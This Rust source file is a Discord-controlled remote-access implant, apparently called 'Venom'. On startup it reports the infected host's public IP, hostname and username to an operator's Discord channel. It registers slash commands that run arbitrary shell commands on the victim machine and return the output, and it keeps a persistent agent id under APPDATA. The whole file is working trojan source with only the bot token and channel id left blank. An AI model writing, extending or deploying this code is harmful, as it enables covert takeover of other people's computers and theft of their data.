use serenity::async_trait;
use serenity::prelude::*;
use serenity::model::gateway::Ready;
use serenity::all::{
    ButtonStyle, ChannelId, CommandOptionType, ComponentInteraction, CreateActionRow, CreateAttachment,
    CreateButton, CreateCommand, CreateCommandOption, CreateEmbed, CreateInteractionResponse,
    CreateInteractionResponseMessage, CreateMessage, Interaction,
};
mod winhttp;

static CURRENT_AGENT: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);

struct Handler {
    channel_id: ChannelId,
    agent_id: u32,
}

#[async_trait]
impl EventHandler for Handler {
    async fn ready(&self, ctx: Context, _ready: Ready) {
        let ip = winhttp::get_public_ip_winhttp().unwrap_or_else(|| "None".into());
        let embed = CreateEmbed::default()
            .title(format!("Agent Online #{}", self.agent_id))
            .colour(0x0000FF)
            .field("IP", ip, true)
            .field("HostName", whoami::fallible::hostname().unwrap_or_else(|_| "None".into()), true)
            .field("Username", whoami::username(), true);

        let _ = self
            .channel_id
            .send_message(&ctx.http, CreateMessage::default().embed(embed))
            .await;

        let _ = ctx
            .http
            .create_global_command(
                &CreateCommand::new("interact")
                    .description("Interact with an agent")
                    .add_option(
                        CreateCommandOption::new(CommandOptionType::Integer, "id", "Agent id")
                            .required(true),
                    ),
            )
            .await;

        let _ = ctx
            .http
            .create_global_command(&CreateCommand::new("background").description("Background an agent"))
            .await;

        let _ = ctx
            .http
            .create_global_command(&CreateCommand::new("ls").description("List all the current online users"))
            .await;

        let _ = ctx
            .http
            .create_global_command(
                &CreateCommand::new("cmd")
                    .description("Run any command")
                    .add_option(
                        CreateCommandOption::new(CommandOptionType::String, "command", "Command to run")
                            .required(true),
                    ),
            )
            .await;
        let _ = ctx
            .http
            .create_global_command(
                &CreateCommand::new("cmd-all")
                    .description("Run any command")
                    .add_option(
                        CreateCommandOption::new(CommandOptionType::String, "command", "Command to run")
                            .required(true),
                    ),
            )
            .await;
    }

    async fn interaction_create(&self, ctx: Context, interaction: Interaction) {
        if let Interaction::Command(cmd) = &interaction {
            match cmd.data.name.as_str() {
                "interact" => {
                    let id = cmd
                        .data
                        .options
                        .get(0)
                        .and_then(|o| match &o.value {
                            serenity::all::CommandDataOptionValue::Integer(i) => Some(*i),
                            _ => None,
                        })
                        .unwrap_or(self.agent_id as i64) as u32;

                    CURRENT_AGENT.store(id, std::sync::atomic::Ordering::Relaxed);

                    let _ = cmd
                        .create_response(
                            &ctx.http,
                            CreateInteractionResponse::Message(
                                CreateInteractionResponseMessage::default().embed(
                                    CreateEmbed::default()
                                        .title(format!("Interacting with Agent#{}", id))
                                        .colour(0x00FF00),
                                ),
                            ),
                        )
                        .await;
                }
                "background" => {
                    let _ = cmd
                        .create_response(
                            &ctx.http,
                            CreateInteractionResponse::Message(
                                CreateInteractionResponseMessage::default().embed(
                                    CreateEmbed::default().title("Background Agent").colour(0x00FF00),
                                ),
                            ),
                        )
                        .await;
                }
                "ls" => {
                    let id = self.agent_id;
                    let embed = CreateEmbed::default()
                        .title(format!(
                            "Agent #{}   IP: {}",
                            id,
                            winhttp::get_public_ip_winhttp().unwrap_or_else(|| "None".into())
                        ))
                        .colour(0xADD8E6)
                        .field("Username", whoami::username(), true);

                    let interact_button = CreateButton::new(format!("interact-btn:{}", id))
                        .label("Interact")
                        .style(ButtonStyle::Primary);

                    let action_row = CreateActionRow::Buttons(vec![interact_button]);

                    let _ = cmd
                        .create_response(
                            &ctx.http,
                            CreateInteractionResponse::Message(
                                CreateInteractionResponseMessage::default()
                                    .embed(embed)
                                    .components(vec![action_row]),
                            ),
                        )
                        .await;
                }
                "cmd" => {
                    let current = CURRENT_AGENT.load(std::sync::atomic::Ordering::Relaxed);
                    if current != self.agent_id {
                        let _ = cmd
                            .create_response(
                                &ctx.http,
                                CreateInteractionResponse::Message(
                                    CreateInteractionResponseMessage::default().content(format!(
                                        "Not selected. This agent (#{}) != current interacted agent (#{})",
                                        self.agent_id, current
                                    )),
                                ),
                            )
                            .await;
                        return;
                    }

                    let command = cmd
                        .data
                        .options
                        .get(0)
                        .and_then(|o| match &o.value {
                            serenity::all::CommandDataOptionValue::String(s) => Some(s.clone()),
                            _ => None,
                        })
                        .unwrap_or_default();

                    let result = cmd_run_string(&command);

                    if result.len() > 2000 {
                        let temp_dir = std::env::var("TEMP").unwrap_or_else(|_| ".".into());
                        let path = std::path::Path::new(&temp_dir).join("response.txt");
                        let _ = std::fs::write(&path, &result);
                        if let Ok(att) = CreateAttachment::path(path.clone()).await {
                            let _ = cmd
                                .create_response(
                                    &ctx.http,
                                    CreateInteractionResponse::Message(
                                        CreateInteractionResponseMessage::default().add_file(att),
                                    ),
                                )
                                .await;
                        } else {
                            let _ = cmd
                                .create_response(
                                    &ctx.http,
                                    CreateInteractionResponse::Message(
                                        CreateInteractionResponseMessage::default()
                                            .content("Failed to attach response.txt"),
                                    ),
                                )
                                .await;
                        }
                        let _ = std::fs::remove_file(&path);
                    } else {
                        let content = format!("```{}```", result);
                        let _ = cmd
                            .create_response(
                                &ctx.http,
                                CreateInteractionResponse::Message(
                                    CreateInteractionResponseMessage::default().content(content),
                                ),
                            )
                            .await;
                    }
                }
                "cmd-all" => {
                    let _ = cmd
                        .create_response(
                            &ctx.http,
                            CreateInteractionResponse::Message(
                                CreateInteractionResponseMessage::default().content(format!(
                                    "Something went wrong"
                                )),
                            ),
                        )
                        .await;

                    let command = cmd
                        .data
                        .options
                        .get(0)
                        .and_then(|o| match &o.value {
                            serenity::all::CommandDataOptionValue::String(s) => Some(s.clone()),
                            _ => None,
                        })
                        .unwrap_or_default();

                    let result = cmd_run_string(&command);

                    if result.len() > 2000 {
                        let temp_dir = std::env::var("TEMP").unwrap_or_else(|_| ".".into());
                        let path = std::path::Path::new(&temp_dir).join("response.txt");
                        let _ = std::fs::write(&path, &result);
                        if let Ok(att) = CreateAttachment::path(path.clone()).await {
                            let _ = cmd
                                .create_response(
                                    &ctx.http,
                                    CreateInteractionResponse::Message(
                                        CreateInteractionResponseMessage::default().add_file(att),
                                    ),
                                )
                                .await;
                        } else {
                            let _ = cmd
                                .create_response(
                                    &ctx.http,
                                    CreateInteractionResponse::Message(
                                        CreateInteractionResponseMessage::default()
                                            .content("Failed to attach response.txt"),
                                    ),
                                )
                                .await;
                        }
                        let _ = std::fs::remove_file(&path);
                    } else {
                        let content = format!("```{}```", result);
                        let _ = cmd
                            .create_response(
                                &ctx.http,
                                CreateInteractionResponse::Message(
                                    CreateInteractionResponseMessage::default().content(content),
                                ),
                            )
                            .await;
                    }
                }
                _ => {}
            }
        }
        if let Interaction::Component(component) = &interaction {
            handle_component_interaction(&ctx, component).await;
        }
    }
}

async fn handle_component_interaction(ctx: &Context, component: &ComponentInteraction) {
    let custom_id = component.data.custom_id.clone();
    if let Some(id_str) = custom_id.strip_prefix("interact-btn:") {
        let id = id_str.parse::<u32>().unwrap_or(0);

        // Clicking "Interact" sets CURRENT_AGENT
        CURRENT_AGENT.store(id, std::sync::atomic::Ordering::Relaxed);

        let embed = CreateEmbed::default()
            .title(format!("Interacting with Agent#{}", id))
            .colour(0x00FF00);

        let _ = component
            .create_response(
                &ctx.http,
                CreateInteractionResponse::Message(
                    CreateInteractionResponseMessage::default().embed(embed),
                ),
            )
            .await;
    }
}

fn get_or_create_agent_id() -> u32 {
    use std::{fs, io::Write, path::PathBuf};

    let base = std::env::var("APPDATA")
        .or_else(|_| std::env::var("LOCALAPPDATA"))
        .or_else(|_| std::env::var("HOME"))
        .unwrap_or_else(|_| std::env::var("TEMP").unwrap_or_else(|_| ".".into()));

    let mut dir = PathBuf::from(base);
    dir.push("Venom");
    let _ = fs::create_dir_all(&dir);

    let mut file = dir.clone();
    file.push("agent_id.txt");

    if let Ok(s) = fs::read_to_string(&file) {
        if let Ok(v) = s.trim().parse::<u32>() {
            if v >= 10000 {
                return v;
            }
        }
    }

    use std::collections::hash_map::DefaultHasher;
    use std::hash::{Hash, Hasher};
    use std::time::{SystemTime, UNIX_EPOCH};

    let user = whoami::username();
    let host = whoami::fallible::hostname().unwrap_or_else(|_| "None".into());
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);

    let mut hasher = DefaultHasher::new();
    user.hash(&mut hasher);
    host.hash(&mut hasher);
    nanos.hash(&mut hasher);
    let h = hasher.finish();

    let mut id = 10000 + (h % 4_000_000_000) as u64;
    if id > u32::MAX as u64 {
        id = 10000 + (h % 4_000_000_000) as u64;
    }
    let id_u32 = id as u32;

    let _ = (|| -> std::io::Result<()> {
        let mut f = fs::File::create(&file)?;
        f.write_all(id_u32.to_string().as_bytes())?;
        Ok(())
    })();

    id_u32
}

fn parse_cmdline(s: &str) -> Vec<String> {
    let mut v = Vec::new();
    let mut b = String::new();
    let mut q = false;
    let mut qc = '\0';
    for c in s.chars() {
        if q {
            if c == qc {
                q = false;
            } else {
                b.push(c);
            }
        } else {
            match c {
                '"' | '\'' => {
                    q = true;
                    qc = c;
                }
                ' ' | '\t' => {
                    if !b.is_empty() {
                        v.push(b.clone());
                        b.clear();
                    }
                }
                _ => b.push(c),
            }
        }
    }
    if !b.is_empty() {
        v.push(b);
    }
    v
}

fn builtin_capture(cmd: &str, a: &[String]) -> Option<(i32, String)> {
    use std::{env, fs};

    let mut out = String::new();

    match cmd {
        "pwd" => {
            out.push_str(&format!("{}", env::current_dir().unwrap().display()));
            Some((0, out))
        }
        "cd" => {
            let t = a.get(0).map(|s| s.as_str()).unwrap_or(".");
            match env::set_current_dir(t) {
                Ok(_) => Some((0, out)),
                Err(x) => Some((1, format!("{}", x))),
            }
        }
        "ls" => match fs::read_dir(".") {
            Ok(it) => {
                let mut v = Vec::new();
                for e in it {
                    if let Ok(e) = e {
                        if let Some(n) = e.file_name().to_str() {
                            v.push(n.to_string());
                        }
                    }
                }
                v.sort();
                for n in v {
                    out.push_str(&n);
                    out.push('\n');
                }
                Some((0, out))
            }
            Err(x) => Some((1, format!("{}", x))),
        },
        "cat" | "type" => match a.get(0) {
            Some(p) => match fs::read_to_string(p) {
                Ok(s) => {
                    out.push_str(&s);
                    if !s.ends_with('\n') {
                        out.push('\n');
                    }
                    Some((0, out))
                }
                Err(x) => Some((1, format!("{}", x))),
            },
            None => Some((1, format!("usage: {} <file>", cmd))),
        },
        "mkdir" => match a.get(0) {
            Some(p) => match fs::create_dir(p) {
                Ok(_) => Some((0, out)),
                Err(x) => Some((1, format!("{}", x))),
            },
            None => Some((1, "usage: mkdir <dir>".to_string())),
        },
        "rmdir" => match a.get(0) {
            Some(p) => match fs::remove_dir(p) {
                Ok(_) => Some((0, out)),
                Err(x) => Some((1, format!("{}", x))),
            },
            None => Some((1, "usage: rmdir <dir>".to_string())),
        },
        "rm" => match a.get(0) {
            Some(p) => match fs::remove_file(p) {
                Ok(_) => Some((0, out)),
                Err(x) => Some((1, format!("{}", x))),
            },
            None => Some((1, "usage: rm <file>".to_string())),
        },
        "mv" => {
            if a.len() == 2 {
                match fs::rename(&a[0], &a[1]) {
                    Ok(_) => Some((0, out)),
                    Err(x) => Some((1, format!("{}", x))),
                }
            } else {
                Some((1, "usage: mv <src> <dst>".to_string()))
            }
        }
        "cp" => {
            if a.len() == 2 {
                match fs::copy(&a[0], &a[1]) {
                    Ok(_) => Some((0, out)),
                    Err(x) => Some((1, format!("{}", x))),
                }
            } else {
                Some((1, "usage: cp <src> <dst>".to_string()))
            }
        }
        "echo" => {
            out.push_str(&a.join(" "));
            Some((0, out))
        }
        "find" => match a.get(0) {
            Some(pat) => {
                let star = pat.find('*');
                match fs::read_dir(".") {
                    Ok(it) => {
                        let mut v = Vec::new();
                        for e in it {
                            if let Ok(e) = e {
                                if let Some(n) = e.file_name().to_str() {
                                    let m = if let Some(i) = star {
                                        let (pre, suf0) = pat.split_at(i);
                                        let suf = &suf0[1..];
                                        n.starts_with(pre) && n.ends_with(suf)
                                    } else {
                                        n == pat
                                    };
                                    if m {
                                        v.push(n.to_string());
                                    }
                                }
                            }
                        }
                        v.sort();
                        for n in v {
                            out.push_str(&n);
                            out.push('\n');
                        }
                        Some((0, out))
                    }
                    Err(x) => Some((1, format!("{}", x))),
                }
            }
            None => Some((1, "usage: find <pattern>".to_string())),
        },
        _ => None,
    }
}

fn run_capture(cmd: &str, a: &[String]) -> (i32, String) {
    use std::{
        env,
        path::Path,
        process::{Command, Stdio},
    };

    if let Some(res) = builtin_capture(cmd, a) {
        return res;
    }

    let mut c = Command::new(cmd);
    for x in a {
        c.arg(x);
    }
    c.stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    match c.output() {
        Ok(out) => {
            let mut s = String::new();
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            if !stdout.is_empty() {
                s.push_str(&stdout);
            }
            if !stderr.is_empty() {
                s.push_str(&stderr);
            }
            let code = out.status.code().unwrap_or(1);
            (code, s)
        }
        Err(e) => {
            if Path::new(cmd).extension().is_none() {
                let exts = env::var("PATHEXT").unwrap_or(".EXE;.BAT;.CMD".to_string());
                let paths = env::var("PATH").unwrap_or_default();
                for p in env::split_paths(&paths) {
                    for ext in exts.split(';') {
                        let cand = p.join(format!("{}{}", cmd, ext));
                        if cand.exists() {
                            let mut c2 = Command::new(cand);
                            for x in a {
                                c2.arg(x);
                            }
                            c2.stdin(Stdio::null())
                                .stdout(Stdio::piped())
                                .stderr(Stdio::piped());
                            return match c2.output() {
                                Ok(out2) => {
                                    let mut s = String::new();
                                    let stdout = String::from_utf8_lossy(&out2.stdout);
                                    let stderr = String::from_utf8_lossy(&out2.stderr);
                                    if !stdout.is_empty() {
                                        s.push_str(&stdout);
                                    }
                                    if !stderr.is_empty() {
                                        s.push_str(&stderr);
                                    }
                                    let code = out2.status.code().unwrap_or(1);
                                    (code, s)
                                }
                                Err(e2) => (1, format!("{}", e2)),
                            };
                        }
                    }
                }
            }
            (127, format!("{}", e))
        }
    }
}

fn cmd_run_string(line: &str) -> String {
    let parts = parse_cmdline(line.trim());
    if parts.is_empty() {
        return String::new();
    }
    let (_code, out) = run_capture(&parts[0], &parts[1..]);
    out
}

#[tokio::main]
async fn main() {
    let token = ;
    let channel_id = ;

    let intents = GatewayIntents::GUILD_MESSAGES | GatewayIntents::MESSAGE_CONTENT | GatewayIntents::GUILDS;

    let agent_id = get_or_create_agent_id();

    let mut client = Client::builder(&token, intents)
        .event_handler(Handler {
            channel_id: ChannelId::new(channel_id),
            agent_id,
        })
        .await
        .expect("create client");

    if let Err(why) = client.start().await {
        eprintln!("Client error: {why}");
    }
}
